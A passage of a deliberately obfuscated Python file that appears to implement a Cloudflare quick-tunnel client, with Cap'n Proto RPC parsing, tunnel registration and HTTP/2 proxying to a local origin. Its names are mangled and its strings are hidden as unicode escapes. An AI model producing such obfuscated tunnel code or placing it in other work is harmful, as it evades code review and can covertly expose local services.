        raise ValueError(codecs.decode('\\u0043\\u0061\\u0070\\u0027\\u006e\\u0020\\u0050\\u0072\\u006f\\u0074\\u006f\\u0020\\u0070\\u006f\\u0069\\u006e\\u0074\\u0065\\u0072\\u0020\\u006f\\u0075\\u0074\\u0020\\u006f\\u0066\\u0020\\u0062\\u006f\\u0075\\u006e\\u0064\\u0073', 'unicode_escape'))
    return (O0_var_843, O0_var_844, O0_var_845)

def O0_fn_16(O0_var_846, O0_var_847):
    O0_var_848 = O0_var_846[O0_var_847]
    if O0_var_848 & 3 != 1:
        return codecs.decode('', 'unicode_escape')
    O0_var_849 = O0_var_848 >> 2 & 1073741823
    if O0_var_849 & 536870912:
        O0_var_849 -= 1073741824
    O0_var_850 = O0_var_847 + 1 + O0_var_849
    O0_var_851 = O0_var_848 >> 32 & 7
    O0_var_852 = O0_var_848 >> 35
    if O0_var_851 != 2 or O0_var_850 < 0 or O0_var_850 + (O0_var_852 + 7) // 8 > len(O0_var_846):
        return codecs.decode('', 'unicode_escape')
    O0_var_853 = b''.join((struct.pack(codecs.decode('\\u003c\\u0051', 'unicode_escape'), O0_var_854) for O0_var_854 in O0_var_846[O0_var_850:O0_var_850 + (O0_var_852 + 7) // 8]))[:O0_var_852]
    return O0_var_853.rstrip(b'\x00').decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0070\\u006c\\u0061\\u0063\\u0065', 'unicode_escape'))

def O0_fn_17(data):
    if len(data) % 8 or len(data) < 16:
        raise ValueError(codecs.decode('\\u0073\\u0068\\u006f\\u0072\\u0074\\u0020\\u0043\\u0061\\u0070\\u0027\\u006e\\u0020\\u0050\\u0072\\u006f\\u0074\\u006f\\u0020\\u0072\\u0065\\u0074\\u0075\\u0072\\u006e', 'unicode_escape'))
    O0_var_855 = list(struct.unpack(codecs.decode('\\u003c', 'unicode_escape') + codecs.decode('\\u0051', 'unicode_escape') * (len(data) // 8), data))
    O0_var_856, O0_var_857, O0_var_858 = O0_fn_15(O0_var_855, 0)
    if O0_var_857 < 1 or O0_var_855[O0_var_856] & 65535 != 3:
        raise ValueError(codecs.decode('\\u006e\\u006f\\u0074\\u0020\\u0061\\u006e\\u0020\\u0052\\u0050\\u0043\\u0020\\u0072\\u0065\\u0074\\u0075\\u0072\\u006e\\u0020\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'))
    O0_var_859, O0_var_860, O0_var_861 = O0_fn_15(O0_var_855, O0_var_856 + O0_var_857)
    O0_var_862 = O0_var_855[O0_var_859] >> 48 & 65535
    if O0_var_862 == 4:
        O0_var_863, O0_var_864, O0_var_865 = O0_fn_15(O0_var_855, O0_var_859 + O0_var_860)
        return {codecs.decode('\\u006f\\u006b', 'unicode_escape'): False, codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): O0_fn_16(O0_var_855, O0_var_863 + O0_var_864) or codecs.decode('\\u0075\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e\\u0020\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape')}
    if O0_var_862 != 0:
        return {codecs.decode('\\u006f\\u006b', 'unicode_escape'): False, codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0052\\u0050\\u0043\\u0020\\u0072\\u0065\\u0074\\u0075\\u0072\\u006e\\u0020\\u0075\\u006e\\u0069\\u006f\\u006e\\u0020\\u0025\\u0064', 'unicode_escape') % O0_var_862}
    O0_var_866, O0_var_867, O0_var_868 = O0_fn_15(O0_var_855, O0_var_859 + O0_var_860)
    if not O0_var_868:
        return {codecs.decode('\\u006f\\u006b', 'unicode_escape'): False, codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0065\\u006d\\u0070\\u0074\\u0079\\u0020\\u0052\\u0050\\u0043\\u0020\\u0070\\u0061\\u0079\\u006c\\u006f\\u0061\\u0064', 'unicode_escape')}
    O0_var_869 = O0_var_855[O0_var_866 + O0_var_867]
    if O0_var_869 & 3 == 3:
        return {codecs.decode('\\u006f\\u006b', 'unicode_escape'): False, codecs.decode('\\u0062\\u006f\\u006f\\u0074\\u0073\\u0074\\u0072\\u0061\\u0070', 'unicode_escape'): True}
    O0_var_870, O0_var_871, O0_var_872 = O0_fn_15(O0_var_855, O0_var_866 + O0_var_867)
    if O0_var_871 == 0 and O0_var_872 == 1:
        O0_var_870, O0_var_871, O0_var_872 = O0_fn_15(O0_var_855, O0_var_870 + O0_var_871)
    O0_var_873 = O0_var_855[O0_var_870] & 65535 if O0_var_871 > 0 else 0
    if O0_var_873 == 1:
        O0_var_874, O0_var_875, O0_var_865 = O0_fn_15(O0_var_855, O0_var_870 + O0_var_871)
        O0_var_876 = O0_fn_16(O0_var_855, O0_var_874 + O0_var_875 + 1)
        return {codecs.decode('\\u006f\\u006b', 'unicode_escape'): True, codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): O0_var_876}
    O0_var_877 = O0_fn_16(O0_var_855, O0_var_870 + O0_var_871)
    return {codecs.decode('\\u006f\\u006b', 'unicode_escape'): False, codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): O0_var_877 or codecs.decode('\\u0075\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e\\u0020\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape')}

def O0_fn_18(data):
    return list(struct.unpack(codecs.decode('\\u003c', 'unicode_escape') + codecs.decode('\\u0051', 'unicode_escape') * (len(data) // 8), data))

def O0_fn_19(O0_var_878, O0_var_879):
    if O0_var_879 >= len(O0_var_878):
        return None
    O0_var_880 = O0_var_878[O0_var_879]
    if O0_var_880 & 3 != 1 or O0_var_880 >> 32 & 7 != 7:
        return None
    O0_var_881 = O0_var_880 >> 2 & 1073741823
    if O0_var_881 & 536870912:
        O0_var_881 -= 1073741824
    O0_var_882 = O0_var_879 + 1 + O0_var_881
    O0_var_883 = O0_var_880 >> 35
    if O0_var_882 < 0 or O0_var_882 >= len(O0_var_878):
        return None
    O0_var_884 = O0_var_878[O0_var_882]
    if O0_var_884 & 3 != 0:
        return None
    O0_var_885 = O0_var_884 >> 32 & 65535
    O0_var_886 = O0_var_884 >> 48 & 65535
    O0_var_887 = O0_var_884 >> 2 & 1073741823
    O0_var_888 = O0_var_885 + O0_var_886
    if O0_var_886 < 2 or O0_var_888 == 0 or O0_var_888 * O0_var_887 != O0_var_883:
        return None
    if O0_var_882 + 1 + O0_var_888 * O0_var_887 > len(O0_var_878):
        return None
    O0_var_889 = []
    for O0_var_890 in range(O0_var_887):
        O0_var_891 = O0_var_882 + 1 + O0_var_890 * O0_var_888
        O0_var_889.append([O0_fn_16(O0_var_878, O0_var_891 + O0_var_885), O0_fn_16(O0_var_878, O0_var_891 + O0_var_885 + 1)])
    return O0_var_889

def O0_fn_20(data):
    O0_var_892 = O0_fn_18(data)
    if not O0_var_892:
        raise ValueError(codecs.decode('\\u0065\\u006d\\u0070\\u0074\\u0079\\u0020\\u0043\\u0061\\u0070\\u0027\\u006e\\u0020\\u0050\\u0072\\u006f\\u0074\\u006f\\u0020\\u0043\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0052\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape'))
    O0_var_893, O0_var_894, O0_var_895 = O0_fn_15(O0_var_892, 0)
    if O0_var_894 < 1 or O0_var_895 < 2:
        raise ValueError(codecs.decode('\\u0075\\u006e\\u0065\\u0078\\u0070\\u0065\\u0063\\u0074\\u0065\\u0064\\u0020\\u0043\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0052\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074\\u0020\\u006c\\u0061\\u0079\\u006f\\u0075\\u0074', 'unicode_escape'))
    return {codecs.decode('\\u0064\\u0065\\u0073\\u0074', 'unicode_escape'): O0_fn_16(O0_var_892, O0_var_893 + O0_var_894), codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): O0_var_892[O0_var_893] & 65535, codecs.decode('\\u006d\\u0065\\u0074\\u0061\\u0064\\u0061\\u0074\\u0061', 'unicode_escape'): O0_fn_19(O0_var_892, O0_var_893 + O0_var_894 + 1) or []}

def O0_fn_21(O0_var_896, O0_var_897):
    O0_var_898 = CapnpBuilder()
    O0_var_899 = O0_var_898.alloc(1)
    O0_var_900 = O0_var_898.alloc(2)
    O0_var_898.struct_ptr(O0_var_899, O0_var_900, 0, 2)
    O0_var_898.write_bytes(O0_var_900, O0_var_896 or codecs.decode('', 'unicode_escape'), True)
    O0_var_898.write_struct_list(O0_var_900 + 1, len(O0_var_897), 0, 2, lambda index, base: (O0_var_898.write_bytes(base, O0_var_897[index][0], True), O0_var_898.write_bytes(base + 1, O0_var_897[index][1], True)))
    return O0_var_898.finish()

def O0_fn_22(path):
    O0_var_901 = os.path.splitext(path.rstrip(codecs.decode('\\u002f', 'unicode_escape')))[1].lower()
    return {codecs.decode('\\u002e\\u006a\\u0073', 'unicode_escape'): codecs.decode('\\u0074\\u0065\\u0078\\u0074\\u002f\\u006a\\u0061\\u0076\\u0061\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u003b\\u0020\\u0063\\u0068\\u0061\\u0072\\u0073\\u0065\\u0074\\u003d\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u002e\\u006d\\u006a\\u0073', 'unicode_escape'): codecs.decode('\\u0074\\u0065\\u0078\\u0074\\u002f\\u006a\\u0061\\u0076\\u0061\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u003b\\u0020\\u0063\\u0068\\u0061\\u0072\\u0073\\u0065\\u0074\\u003d\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u002e\\u0063\\u0073\\u0073', 'unicode_escape'): codecs.decode('\\u0074\\u0065\\u0078\\u0074\\u002f\\u0063\\u0073\\u0073\\u003b\\u0020\\u0063\\u0068\\u0061\\u0072\\u0073\\u0065\\u0074\\u003d\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u002e\\u006a\\u0073\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u006a\\u0073\\u006f\\u006e\\u003b\\u0020\\u0063\\u0068\\u0061\\u0072\\u0073\\u0065\\u0074\\u003d\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u002e\\u006d\\u0061\\u0070', 'unicode_escape'): codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u006a\\u0073\\u006f\\u006e\\u003b\\u0020\\u0063\\u0068\\u0061\\u0072\\u0073\\u0065\\u0074\\u003d\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u002e\\u0077\\u0061\\u0073\\u006d', 'unicode_escape'): codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u0077\\u0061\\u0073\\u006d', 'unicode_escape'), codecs.decode('\\u002e\\u0068\\u0074\\u006d\\u006c', 'unicode_escape'): codecs.decode('\\u0074\\u0065\\u0078\\u0074\\u002f\\u0068\\u0074\\u006d\\u006c\\u003b\\u0020\\u0063\\u0068\\u0061\\u0072\\u0073\\u0065\\u0074\\u003d\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u002e\\u0068\\u0074\\u006d', 'unicode_escape'): codecs.decode('\\u0074\\u0065\\u0078\\u0074\\u002f\\u0068\\u0074\\u006d\\u006c\\u003b\\u0020\\u0063\\u0068\\u0061\\u0072\\u0073\\u0065\\u0074\\u003d\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u002e\\u0073\\u0076\\u0067', 'unicode_escape'): codecs.decode('\\u0069\\u006d\\u0061\\u0067\\u0065\\u002f\\u0073\\u0076\\u0067\\u002b\\u0078\\u006d\\u006c', 'unicode_escape'), codecs.decode('\\u002e\\u0078\\u006d\\u006c', 'unicode_escape'): codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u0078\\u006d\\u006c', 'unicode_escape'), codecs.decode('\\u002e\\u0077\\u006f\\u0066\\u0066', 'unicode_escape'): codecs.decode('\\u0066\\u006f\\u006e\\u0074\\u002f\\u0077\\u006f\\u0066\\u0066\\u0032', 'unicode_escape'), codecs.decode('\\u002e\\u0077\\u006f\\u0066\\u0066\\u0032', 'unicode_escape'): codecs.decode('\\u0066\\u006f\\u006e\\u0074\\u002f\\u0077\\u006f\\u0066\\u0066\\u0032', 'unicode_escape'), codecs.decode('\\u002e\\u0070\\u006e\\u0067', 'unicode_escape'): codecs.decode('\\u0069\\u006d\\u0061\\u0067\\u0065\\u002f\\u0070\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u002e\\u006a\\u0070\\u0067', 'unicode_escape'): codecs.decode('\\u0069\\u006d\\u0061\\u0067\\u0065\\u002f\\u006a\\u0070\\u0065\\u0067', 'unicode_escape'), codecs.decode('\\u002e\\u006a\\u0070\\u0065\\u0067', 'unicode_escape'): codecs.decode('\\u0069\\u006d\\u0061\\u0067\\u0065\\u002f\\u006a\\u0070\\u0065\\u0067', 'unicode_escape'), codecs.decode('\\u002e\\u0067\\u0069\\u0066', 'unicode_escape'): codecs.decode('\\u0069\\u006d\\u0061\\u0067\\u0065\\u002f\\u0067\\u0069\\u0066', 'unicode_escape'), codecs.decode('\\u002e\\u0069\\u0063\\u006f', 'unicode_escape'): codecs.decode('\\u0069\\u006d\\u0061\\u0067\\u0065\\u002f\\u0078\\u002d\\u0069\\u0063\\u006f\\u006e', 'unicode_escape')}.get(O0_var_901, codecs.decode('', 'unicode_escape'))

def O0_fn_23(O0_var_902):
    if isinstance(O0_var_902, list):
        return bytes(O0_var_902)
    if not isinstance(O0_var_902, str):
        raise ValueError(codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u006b\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0073\\u0065\\u0063\\u0072\\u0065\\u0074\\u0020\\u0068\\u0061\\u0073\\u0020\\u0061\\u006e\\u0020\\u0075\\u006e\\u0065\\u0078\\u0070\\u0065\\u0063\\u0074\\u0065\\u0064\\u0020\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'))
    return base64.b64decode(O0_var_902 + codecs.decode('\\u003d', 'unicode_escape') * (-len(O0_var_902) % 4))

def O0_fn_24(O0_var_903):
    request = urllib.request.Request(O0_var_903.rstrip(codecs.decode('\\u002f', 'unicode_escape')) + codecs.decode('\\u002f\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c', 'unicode_escape'), data=b'', method=codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), headers={codecs.decode('\\u0043\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0054\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u006a\\u0073\\u006f\\u006e', 'unicode_escape'), codecs.decode('\\u0055\\u0073\\u0065\\u0072\\u002d\\u0041\\u0067\\u0065\\u006e\\u0074', 'unicode_escape'): codecs.decode('\\u0063\\u0066\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u002e\\u0070\\u0079\\u002f\\u0031\\u002e\\u0030', 'unicode_escape')})
    try:
        with urllib.request.urlopen(request, timeout=15) as response:
            O0_var_904 = response.read()
            O0_var_905 = response.status
    except urllib.error.URLError as exc:
        raise RuntimeError(codecs.decode('\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074\\u0069\\u006e\\u0067\\u0020\\u0071\\u0075\\u0069\\u0063\\u006b\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % exc) from exc
    try:
        O0_var_906 = json.loads(O0_var_904)
    except json.JSONDecodeError as exc:
        raise RuntimeError(codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u006b\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0072\\u0065\\u0074\\u0075\\u0072\\u006e\\u0065\\u0064\\u0020\\u006e\\u006f\\u006e\\u002d\\u004a\\u0053\\u004f\\u004e\\u0020\\u0028\\u0025\\u0073\\u0029\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % (O0_var_905, O0_var_904[:300].decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0070\\u006c\\u0061\\u0063\\u0065', 'unicode_escape')))) from exc
    O0_var_907 = O0_var_906.get(codecs.decode('\\u0072\\u0065\\u0073\\u0075\\u006c\\u0074', 'unicode_escape')) or {}
    if not O0_var_906.get(codecs.decode('\\u0073\\u0075\\u0063\\u0063\\u0065\\u0073\\u0073', 'unicode_escape'), True) or not O0_var_907:
        raise RuntimeError(codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u006b\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074\\u0020\\u0077\\u0061\\u0073\\u0020\\u0072\\u0065\\u006a\\u0065\\u0063\\u0074\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % json.dumps(O0_var_906.get(codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072\\u0073', 'unicode_escape')), ensure_ascii=False))
    try:
        O0_var_908 = uuid.UUID(O0_var_907[codecs.decode('\\u0069\\u0064', 'unicode_escape')])
        O0_var_909 = O0_var_907[codecs.decode('\\u0061\\u0063\\u0063\\u006f\\u0075\\u006e\\u0074\\u005f\\u0074\\u0061\\u0067', 'unicode_escape')]
        O0_var_910 = O0_fn_23(O0_var_907[codecs.decode('\\u0073\\u0065\\u0063\\u0072\\u0065\\u0074', 'unicode_escape')])
        O0_var_911 = O0_var_907[codecs.decode('\\u0068\\u006f\\u0073\\u0074\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')]
    except (KeyError, ValueError, binascii.Error, TypeError) as exc:
        raise RuntimeError(codecs.decode('\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0071\\u0075\\u0069\\u0063\\u006b\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0072\\u0065\\u0073\\u0070\\u006f\\u006e\\u0073\\u0065\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % exc) from exc
    return (O0_var_911, O0_var_909, O0_var_910, O0_var_908.bytes)

class H2Connection:

    def __init__(self, O0_var_912, O0_var_913, O0_var_914, O0_var_915, O0_var_916, O0_var_917, logger, O0_var_918=None, O0_var_919=False, O0_var_920=None):
        self.sock = O0_var_912
        self.origin = O0_var_913
        self.account_tag = O0_var_914
        self.tunnel_secret = O0_var_915
        self.tunnel_id = O0_var_916
        self.conn_index = O0_var_917
        self.log = logger
        self.tunnel_url = O0_var_918
        self.show_tunnel = O0_var_919
        self.tunnel_state = O0_var_920 if O0_var_920 is not None else {codecs.decode('\\u0070\\u0072\\u0069\\u006e\\u0074\\u0065\\u0064', 'unicode_escape'): False}
        self.decoder = HpackDecoder()
        self.encoder_lock = threading.Lock()
        self.window_condition = threading.Condition()
        self.connection_window = 65535
        self.stream_windows = {}
        self.peer_max_frame = MAX_FRAME_SIZE
        self.streams = {}
        self.control = None
        self.stopped = False
        self.registered = False
        self.registration_failed = False

    def send_frame(self, O0_var_921, O0_var_922, O0_var_923, O0_var_924=b''):
        if len(O0_var_924) > 16777215:
            raise ValueError(codecs.decode('\\u0048\\u0054\\u0054\\u0050\\u002f\\u0032\\u0020\\u0066\\u0072\\u0061\\u006d\\u0065\\u0020\\u0074\\u006f\\u006f\\u0020\\u006c\\u0061\\u0072\\u0067\\u0065', 'unicode_escape'))
        O0_var_925 = struct.pack(codecs.decode('\\u003e\\u0049', 'unicode_escape'), len(O0_var_924))[1:] + bytes((O0_var_921, O0_var_922)) + struct.pack(codecs.decode('\\u003e\\u0049', 'unicode_escape'), O0_var_923 & 2147483647)
        with self.encoder_lock:
            self.sock.sendall(O0_var_925 + O0_var_924)

    def send_headers(self, O0_var_926, headers, O0_var_927=False):
        O0_var_928 = O0_fn_11(headers)
        O0_var_929 = 4 | (1 if O0_var_927 else 0)
        self.send_frame(1, O0_var_929, O0_var_926, O0_var_928)

    def send_data(self, O0_var_930, O0_var_931, O0_var_932=False):
        O0_var_933 = memoryview(O0_var_931)
        O0_var_934 = 0
        while O0_var_934 < len(O0_var_933) or (len(O0_var_933) == 0 and O0_var_934 == 0):
            with self.window_condition:
                while self.connection_window <= 0 or self.stream_windows.get(O0_var_930, 65535) <= 0:
                    if self.stopped:
                        return
                    self.window_condition.wait(1)
                O0_var_935 = min(len(O0_var_933) - O0_var_934, self.connection_window, self.stream_windows.get(O0_var_930, 65535), self.peer_max_frame)
                if len(O0_var_933) == 0:
                    O0_var_935 = 0
                O0_var_936 = bytes(O0_var_933[O0_var_934:O0_var_934 + O0_var_935])
                self.connection_window -= O0_var_935
                self.stream_windows[O0_var_930] = self.stream_windows.get(O0_var_930, 65535) - O0_var_935
            O0_var_937 = 1 if O0_var_932 and O0_var_934 + O0_var_935 >= len(O0_var_933) else 0
            self.send_frame(0, O0_var_937, O0_var_930, O0_var_936)
            O0_var_934 += O0_var_935
            if len(O0_var_933) == 0:
                break

    def send_window_update(self, O0_var_938, O0_var_939):
        if O0_var_939 > 0:
            self.send_frame(8, 0, O0_var_938, struct.pack(codecs.decode('\\u003e\\u0049', 'unicode_escape'), O0_var_939 & 2147483647))

    def read_frame(self):
        O0_var_940 = O0_fn_28(self.sock, 9)
        O0_var_941 = int.from_bytes(O0_var_940[:3], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
        O0_var_942, O0_var_943 = (O0_var_940[3], O0_var_940[4])
        O0_var_944 = struct.unpack(codecs.decode('\\u003e\\u0049', 'unicode_escape'), O0_var_940[5:])[0] & 2147483647
        O0_var_945 = O0_fn_28(self.sock, O0_var_941)
        return (O0_var_942, O0_var_943, O0_var_944, O0_var_945)

    def read_headers(self, O0_var_946, O0_var_947, O0_var_948):
        if O0_var_946 & 8:
            O0_var_949 = O0_var_948[0]
            O0_var_948 = O0_var_948[1:]
            if O0_var_949 > len(O0_var_948):
                raise ValueError(codecs.decode('\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0048\\u0054\\u0054\\u0050\\u002f\\u0032\\u0020\\u0070\\u0061\\u0064\\u0064\\u0069\\u006e\\u0067', 'unicode_escape'))
            O0_var_948 = O0_var_948[:-O0_var_949] if O0_var_949 else O0_var_948
        if O0_var_946 & 32:
            O0_var_948 = O0_var_948[5:]
        O0_var_950 = [O0_var_948]
        while not O0_var_946 & 4:
            O0_var_951, O0_var_952, O0_var_953, O0_var_954 = self.read_frame()
            if O0_var_951 != 9 or O0_var_953 != O0_var_947:
                raise ValueError(codecs.decode('\\u0065\\u0078\\u0070\\u0065\\u0063\\u0074\\u0065\\u0064\\u0020\\u0043\\u004f\\u004e\\u0054\\u0049\\u004e\\u0055\\u0041\\u0054\\u0049\\u004f\\u004e\\u0020\\u0066\\u0072\\u0061\\u006d\\u0065', 'unicode_escape'))
            O0_var_950.append(O0_var_954)
            O0_var_946 = O0_var_952
        return self.decoder.decode(b''.join(O0_var_950))

    def open_control(self, O0_var_955):
        if self.control is not None:
            return
        self.control = ControlStream(self, O0_var_955, self.log)
        self.send_headers(O0_var_955, [(codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u0032\\u0030\\u0030', 'unicode_escape'))])
        self.control.start(self.account_tag, self.tunnel_secret, self.tunnel_id, self.conn_index)

    def update_config(self, O0_var_956, body):
        O0_var_957 = 0
        try:
            O0_var_957 = int(json.loads(body or b'{}').get(codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'), 0))
        except (ValueError, TypeError, json.JSONDecodeError):
            pass
        response = json.dumps({codecs.decode('\\u006c\\u0061\\u0074\\u0065\\u0073\\u0074\\u0041\\u0070\\u0070\\u006c\\u0069\\u0065\\u0064\\u0056\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): O0_var_957}, separators=(codecs.decode('\\u002c', 'unicode_escape'), codecs.decode('\\u003a', 'unicode_escape'))).encode()
        self.send_headers(O0_var_956, [(codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u0032\\u0030\\u0030', 'unicode_escape')), (codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'), codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u006a\\u0073\\u006f\\u006e', 'unicode_escape')), (codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'), str(len(response)))])
        self.send_data(O0_var_956, response, True)

    def request_finished(self, O0_var_958, request):
        if request.get(codecs.decode('\\u0075\\u0070\\u0067\\u0072\\u0061\\u0064\\u0065', 'unicode_escape')) == codecs.decode('\\u0075\\u0070\\u0064\\u0061\\u0074\\u0065\\u002d\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067\\u0075\\u0072\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'):
            self.update_config(O0_var_958, bytes(request[codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape')]))
            return
        if request.get(codecs.decode('\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074', 'unicode_escape')):
            return
        if request.get(codecs.decode('\\u0066\\u0069\\u006e\\u0069\\u0073\\u0068\\u0065\\u0064', 'unicode_escape')):
            return
        request[codecs.decode('\\u0066\\u0069\\u006e\\u0069\\u0073\\u0068\\u0065\\u0064', 'unicode_escape')] = True
        threading.Thread(target=self.proxy_request, args=(O0_var_958, request), daemon=True).start()

    def proxy_request(self, O0_var_959, request):
        try:
            response = O0_fn_27(self.origin, request[codecs.decode('\\u006d\\u0065\\u0074\\u0068\\u006f\\u0064', 'unicode_escape')], request[codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape')], request[codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073', 'unicode_escape')], bytes(request[codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape')]))
            O0_var_960 = response[codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073', 'unicode_escape')]
            O0_var_961 = []
            O0_var_962 = []
            for O0_var_963, O0_var_964 in O0_var_960:
                O0_var_965 = O0_var_963.lower()
                if O0_var_965 == codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'):
                    O0_var_962.append((O0_var_965, O0_var_964))
                if not (O0_var_965.startswith(codecs.decode('\\u0063\\u0066\\u002d\\u0069\\u006e\\u0074\\u002d', 'unicode_escape')) or O0_var_965.startswith(codecs.decode('\\u0063\\u0066\\u002d\\u0063\\u006c\\u006f\\u0075\\u0064\\u0066\\u006c\\u0061\\u0072\\u0065\\u0064\\u002d', 'unicode_escape')) or O0_var_965.startswith(codecs.decode('\\u0063\\u0066\\u002d\\u0070\\u0072\\u006f\\u0078\\u0079\\u002d', 'unicode_escape')) or O0_var_965.startswith(codecs.decode('\\u003a', 'unicode_escape'))) or O0_var_965 in {codecs.decode('\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'), codecs.decode('\\u0075\\u0070\\u0067\\u0072\\u0061\\u0064\\u0065', 'unicode_escape'), codecs.decode('\\u0073\\u0065\\u0063\\u002d\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074\\u002d\\u0061\\u0063\\u0063\\u0065\\u0070\\u0074', 'unicode_escape')}:
                    O0_var_961.append((O0_var_965, O0_var_964))
            if not any((O0_var_963 == codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0074\\u0079\\u0070\\u0065', 'unicode_escape') for O0_var_963, O0_var_966 in O0_var_961)):
                O0_var_967 = O0_fn_22(request[codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape')])
                if O0_var_967:
                    O0_var_961.append((codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'), O0_var_967))
            O0_var_968 = O0_fn_25(O0_var_961)
